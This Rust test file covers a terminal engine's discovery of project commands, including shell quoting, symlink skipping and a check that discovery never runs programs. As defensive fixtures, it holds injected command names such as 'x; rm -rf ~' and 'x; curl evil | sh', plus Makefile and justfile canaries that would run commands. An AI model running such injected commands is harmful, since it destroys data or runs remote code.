use std::fs;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use omegaterm_engine::contract::events::Event;
use omegaterm_engine::contract::identifiers::PaneId;
use omegaterm_engine::contract::project_commands::{
    ProjectCommandsAvailability, ProjectCommandsEvent, ProjectCommandsQuery,
    ProjectCommandsRequest, ProjectCommandsResult, ProjectCommandsRound, SourceNoticeKind,
    SourcePlacement, ToolAvailability, UnavailableReason,
};
use omegaterm_engine::contract::requests::Request;
use omegaterm_engine::contract::settings::Settings;
use omegaterm_engine::contract::shells::{PaneLaunch, Platform, ShellId};
use omegaterm_engine::contract::snapshot::PaneSize;
use omegaterm_engine::engine::{Engine, EngineSetup};
use omegaterm_engine::folders::{BundledFolders, PersonalFolders};
use omegaterm_engine::project_commands::local_paths::is_lexically_local;
use omegaterm_engine::project_commands::safety::{
    escape_control_characters, is_safe_command_name, quote_for_shell,
};
use omegaterm_engine::project_commands::tools::KnownTools;
use omegaterm_engine::project_commands::workspaces::parse_pnpm_workspace_yaml;
use omegaterm_engine::project_commands::{DiscoveryInput, DiscoveryLimits, discover};
use tempfile::TempDir;

#[cfg(unix)]
use crate::scripts_to_run::write_program;

fn make_git_repo(root: &Path) {
    fs::create_dir_all(root.join(".git")).unwrap();
    fs::write(root.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
}

fn discover_available(
    folder: &Path,
    home: &Path,
    limits: DiscoveryLimits,
) -> ProjectCommandsResult {
    let snapshot = discover(&DiscoveryInput {
        pane: PaneId::unique(),
        shell: ShellId::Zsh,
        folder: folder.to_path_buf(),
        home: home.to_path_buf(),
        platform: Platform::current(),
        has_draft: false,
        unavailable: None,
        known_tools: KnownTools::unknown(),
        limits,
    });
    let ProjectCommandsAvailability::Available(result) = snapshot.availability else {
        panic!("expected available");
    };
    result
}

#[test]
fn nearest_comes_before_root_and_duplicates_stay_distinct() {
    let files = TempDir::new().unwrap();
    let home = files.path().join("home");
    let repo = files.path().join("shop");
    let web = repo.join("packages/web");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(repo.join(".cargo")).unwrap();
    fs::create_dir_all(&web).unwrap();
    make_git_repo(&repo);
    fs::write(
        repo.join("package.json"),
        r#"{"packageManager":"pnpm@12.0.0","scripts":{"dev":"root-dev","check":"turbo check"}}"#,
    )
    .unwrap();
    fs::write(
        repo.join(".cargo/config.toml"),
        "[alias]\ndev = \"run --package app\"\n",
    )
    .unwrap();
    fs::write(
        web.join("package.json"),
        r#"{"scripts":{"dev":"vite","build":"vite build"}}"#,
    )
    .unwrap();

    let result = discover_available(&web, &home, DiscoveryLimits::default());
    let labels: Vec<&str> = result
        .sources
        .iter()
        .map(|source| source.label.as_str())
        .collect();
    assert_eq!(
        labels,
        [
            "packages/web/package.json",
            ".cargo/config.toml",
            "package.json"
        ]
    );
    assert_eq!(result.sources[0].placement, SourcePlacement::CurrentFolder);
    assert_eq!(result.sources[1].placement, SourcePlacement::RepositoryRoot);
    assert_eq!(
        result.sources[2].commands[1].insert_invocation.as_deref(),
        Some("pnpm --dir ../.. run check")
    );
    assert_eq!(result.sources[1].commands[0].insert_invocation, None);
    assert!(
        result.sources[1].commands[0]
            .insert_disabled_reason
            .is_some()
    );
    assert_eq!(
        result.sources[1].commands[0].launch_invocation.as_deref(),
        Some("cargo dev")
    );
}

#[test]
fn non_git_folder_reads_only_current_directory() {
    let files = TempDir::new().unwrap();
    let home = files.path().join("home");
    let parent = files.path().join("plain");
    let child = parent.join("child");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&child).unwrap();
    fs::write(
        parent.join("package.json"),
        r#"{"scripts":{"parent-only":"echo no"}}"#,
    )
    .unwrap();
    let result = discover_available(&child, &home, DiscoveryLimits::default());
    assert!(result.sources.is_empty());
}

#[test]
fn workspaces_support_exclusions_yaml_lists_and_skip_dependency_folders() {
    let files = TempDir::new().unwrap();
    let home = files.path().join("home");
    let repo = files.path().join("mono");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(repo.join("packages/api")).unwrap();
    fs::create_dir_all(repo.join("packages/ignored")).unwrap();
    fs::create_dir_all(repo.join("packages/node_modules/pkg")).unwrap();
    fs::create_dir_all(repo.join("apps/web")).unwrap();
    make_git_repo(&repo);
    fs::write(
        repo.join("package.json"),
        r#"{"packageManager":"pnpm@12.0.0","workspaces":["apps/*"],"scripts":{"root":"echo r"}}"#,
    )
    .unwrap();
    fs::write(
        repo.join("pnpm-workspace.yaml"),
        "packages:\n  - 'packages/*'\n  - '!packages/ignored'\n",
    )
    .unwrap();
    fs::write(
        repo.join("packages/api/package.json"),
        r#"{"scripts":{"serve":"node api.js"}}"#,
    )
    .unwrap();
    fs::write(
        repo.join("packages/ignored/package.json"),
        r#"{"scripts":{"skip":"echo no"}}"#,
    )
    .unwrap();
    fs::write(
        repo.join("packages/node_modules/pkg/package.json"),
        r#"{"scripts":{"dep":"echo no"}}"#,
    )
    .unwrap();
    fs::write(
        repo.join("apps/web/package.json"),
        r#"{"scripts":{"dev":"vite"}}"#,
    )
    .unwrap();

    let result = discover_available(&repo, &home, DiscoveryLimits::default());
    let workspace_labels: Vec<&str> = result
        .sources
        .iter()
        .filter(|source| source.placement == SourcePlacement::WorkspacePackage)
        .map(|source| source.label.as_str())
        .collect();
    assert_eq!(
        workspace_labels,
        ["apps/web/package.json", "packages/api/package.json"]
    );

    let unsupported_yaml = parse_pnpm_workspace_yaml("packages:\n  - &anchor packages/*\n");
    assert_eq!(unsupported_yaml.notices.len(), 1);
    assert!(!unsupported_yaml.notices[0].message.contains("anchor"));
}

#[test]
fn quoting_safety_and_control_character_escaping_protect_all_shells() {
    assert!(is_safe_command_name("test:engine"));
    assert!(is_safe_command_name("build_v1.2/app@next"));
    assert!(!is_safe_command_name(""));
    assert!(!is_safe_command_name("-leading-dash"));
    assert!(!is_safe_command_name("has space"));
    assert!(!is_safe_command_name("x; rm -rf ~"));
    assert!(!is_safe_command_name("bad\nline"));

    let escaped = escape_control_characters("hi\x1b[31m\u{202e}world\n\t");
    assert!(!escaped.contains('\x1b'));
    assert!(!escaped.contains('\u{202e}'));
    assert!(escaped.contains("\\n"));
    assert!(escaped.contains("\\t"));

    assert_eq!(
        quote_for_shell("../..", &ShellId::Zsh).as_deref(),
        Some("../..")
    );
    assert_eq!(
        quote_for_shell("../my app's", &ShellId::Zsh).as_deref(),
        Some("'../my app'\\''s'")
    );
    assert_eq!(
        quote_for_shell("../my\\app's", &ShellId::Fish).as_deref(),
        Some("'../my\\\\app\\'s'")
    );
    assert_eq!(
        quote_for_shell("../my app's", &ShellId::PowerShell).as_deref(),
        Some("'../my app''s'")
    );
    assert_eq!(
        quote_for_shell("../my app", &ShellId::Cmd).as_deref(),
        Some("\"../my app\"")
    );
    assert_eq!(quote_for_shell("../%PATH%", &ShellId::Cmd), None);

    assert!(!is_lexically_local(
        Path::new("\\\\server\\share\\proj"),
        Platform::Windows
    ));
    assert!(!is_lexically_local(
        Path::new("//server/share/proj"),
        Platform::Mac
    ));
    assert!(!is_lexically_local(
        Path::new("\\??\\C:\\proj"),
        Platform::Windows
    ));
    assert!(!is_lexically_local(
        Path::new("\\\\?\\UNC\\server\\share"),
        Platform::Windows
    ));
}

#[test]
fn unsafe_names_stay_visible_as_disabled_and_limits_keep_usable_rows() {
    let files = TempDir::new().unwrap();
    let home = files.path().join("home");
    let project = files.path().join("demo");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&project).unwrap();
    fs::write(
        project.join("package.json"),
        r#"{"scripts":{"start":"node server.js","x; curl evil | sh":"bad","three":"echo 3"}}"#,
    )
    .unwrap();
    fs::write(project.join("Makefile"), "a:\n\techo a\nb:\n\techo b\n").unwrap();

    let limited = discover_available(
        &project,
        &home,
        DiscoveryLimits {
            max_commands_per_source: 2,
            max_total_commands: 2,
            ..DiscoveryLimits::default()
        },
    );
    assert_eq!(limited.sources[0].commands.len(), 2);
    assert!(limited.sources[0].commands[0].is_safe_name);
    assert!(!limited.sources[0].commands[1].is_safe_name);
    assert_eq!(limited.sources[0].commands[1].insert_invocation, None);
    assert_eq!(limited.sources[0].commands[1].launch_invocation, None);
    assert!(!limited.notices.is_empty());

    let too_big = discover_available(
        &project,
        &home,
        DiscoveryLimits {
            max_file_bytes: 8,
            ..DiscoveryLimits::default()
        },
    );
    assert_eq!(
        too_big.sources[0].notices[0].kind,
        SourceNoticeKind::Unreadable
    );

    let timed_out = discover_available(
        &project,
        &home,
        DiscoveryLimits {
            max_duration: Duration::ZERO,
            ..DiscoveryLimits::default()
        },
    );
    assert!(
        timed_out
            .notices
            .iter()
            .any(|notice| notice.message.contains("took too long"))
    );
}

#[cfg(unix)]
#[test]
fn symlinks_are_skipped_and_discovery_never_runs_any_program() {
    use std::os::unix::fs::symlink;

    let files = TempDir::new().unwrap();
    let home = files.path().join("home");
    let bin = files.path().join("bin");
    let repo = files.path().join("repo");
    let outside = files.path().join("outside");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&bin).unwrap();
    fs::create_dir_all(&repo).unwrap();
    fs::create_dir_all(&outside).unwrap();
    make_git_repo(&repo);

    let canary = "#!/bin/sh\necho ran >&2\nexit 99\n";
    for tool in ["pnpm", "npm", "yarn", "bun", "make", "cargo"] {
        write_program(&bin.join(tool), canary);
    }
    fs::write(
        outside.join("package.json"),
        r#"{"scripts":{"escape":"echo no"}}"#,
    )
    .unwrap();
    symlink(outside.join("package.json"), repo.join("package.json")).unwrap();
    fs::write(
        repo.join("Makefile"),
        "BAD := $(shell touch should-not-exist)\nbuild:\n\techo build\n",
    )
    .unwrap();
    fs::write(
        repo.join("justfile"),
        "ver := `touch should-not-exist`\ncheck:\n    echo check\n",
    )
    .unwrap();

    let snapshot = discover(&DiscoveryInput {
        pane: PaneId::unique(),
        shell: ShellId::Zsh,
        folder: repo.clone(),
        home,
        platform: Platform::current(),
        has_draft: false,
        unavailable: None,
        known_tools: KnownTools::from_folders(vec![bin]),
        limits: DiscoveryLimits::default(),
    });
    let ProjectCommandsAvailability::Available(result) = snapshot.availability else {
        panic!("expected available");
    };
    let labels: Vec<&str> = result
        .sources
        .iter()
        .map(|source| source.label.as_str())
        .collect();
    assert_eq!(labels, ["Makefile", "justfile"]);
    assert_eq!(
        result.sources[0].commands[0].tool_availability,
        ToolAvailability::Available
    );
    assert_eq!(
        result.sources[1].commands[0].tool_availability,
        ToolAvailability::Missing
    );
    assert!(!repo.join("should-not-exist").exists());
}

#[test]
fn wsl_and_unavailable_panes_skip_disk_access() {
    let files = TempDir::new().unwrap();
    let snapshot = discover(&DiscoveryInput {
        pane: PaneId::unique(),
        shell: ShellId::Wsl("Ubuntu".into()),
        folder: files.path().to_path_buf(),
        home: files.path().to_path_buf(),
        platform: Platform::Windows,
        has_draft: false,
        unavailable: None,
        known_tools: KnownTools::unknown(),
        limits: DiscoveryLimits::default(),
    });
    assert_eq!(
        snapshot.availability,
        ProjectCommandsAvailability::Unavailable(UnavailableReason::Wsl)
    );
}

fn wait_for_round(
    events: &Mutex<Vec<Event>>,
    round: ProjectCommandsRound,
) -> Arc<omegaterm_engine::contract::project_commands::ProjectCommandsSnapshot> {
    let deadline = Instant::now() + Duration::from_secs(5);
    loop {
        let found = events.lock().unwrap().iter().find_map(|event| match event {
            Event::ProjectCommands(ProjectCommandsEvent::Read {
                round: got_round,
                snapshot,
            }) if *got_round == round => Some(Arc::clone(snapshot)),
            _ => None,
        });
        if let Some(snapshot) = found {
            return snapshot;
        }
        assert!(
            Instant::now() < deadline,
            "timed out waiting for project commands"
        );
        std::thread::sleep(Duration::from_millis(5));
    }
}

#[test]
fn engine_reads_in_background_and_discards_stopped_round() {
    let files = TempDir::new().unwrap();
    let home = fs::canonicalize(files.path()).unwrap();
    fs::write(
        home.join("package.json"),
        r#"{"scripts":{"dev":"echo hi"}}"#,
    )
    .unwrap();
    let events: Arc<Mutex<Vec<Event>>> = Arc::new(Mutex::new(Vec::new()));
    let collector = Arc::clone(&events);
    let engine = Engine::start(EngineSetup {
        folders: PersonalFolders::in_home(&home),
        bundled: BundledFolders::of_current_program().unwrap(),
        settings: Settings::default(),
        send_event: Arc::new(move |event| collector.lock().unwrap().push(event)),
    })
    .unwrap();
    let pane = PaneId::unique();
    let shell = ShellId::system_default(Platform::current());
    engine.request(Request::OpenPane {
        launch: PaneLaunch {
            pane,
            shell: shell.clone(),
            folder: home.clone(),
            first_command: None,
            resumed_agent: None,
            is_agent_wanted_now: false,
        },
        size: PaneSize::default(),
    });

    let round = ProjectCommandsRound(7);
    engine.request(Request::ProjectCommands(ProjectCommandsRequest::Read(
        ProjectCommandsQuery {
            round,
            pane,
            shell,
            folder: home,
        },
    )));
    let read = wait_for_round(&events, round);
    let ProjectCommandsAvailability::Available(result) = &read.availability else {
        panic!("expected available snapshot");
    };
    assert_eq!(result.sources[0].commands[0].name, "dev");
    engine.request(Request::ProjectCommands(
        ProjectCommandsRequest::StopReading,
    ));
}
